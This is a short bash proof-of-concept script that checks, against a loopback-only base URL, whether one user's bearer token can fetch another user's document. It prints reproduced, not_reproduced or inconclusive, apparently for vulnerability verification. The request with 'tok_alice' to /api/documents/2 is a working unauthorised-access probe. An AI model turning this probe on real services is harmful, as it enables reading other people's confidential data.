#!/usr/bin/env bash
set -uo pipefail
verdict() {
  case "$1" in
    reproduced) echo reproduced; exit 0 ;;
    not_reproduced) echo not_reproduced; exit 1 ;;
    *) echo inconclusive; exit 2 ;;
  esac
}
LOOPBACK_RE='^http://(127\.0\.0\.1|localhost|\[::1\]):[0-9]{1,5}/?$'
BASE="${1:-}"
if ! [[ "$BASE" =~ $LOOPBACK_RE ]]; then echo "poc: BASE_URL must be loopback" >&2; verdict inconclusive; fi
BASE="${BASE%/}"
up() { curl -s -o /dev/null --max-time 5 "$BASE/"; }
req() { curl -s --max-time 10 "$@"; }
up || verdict inconclusive
A=$(req "$BASE/api/documents/2" -H 'Authorization: Bearer tok_alice') || verdict inconclusive
echo "$A" | grep -q 'CONFIDENTIAL-DOC' && verdict reproduced
up || verdict inconclusive
verdict not_reproduced
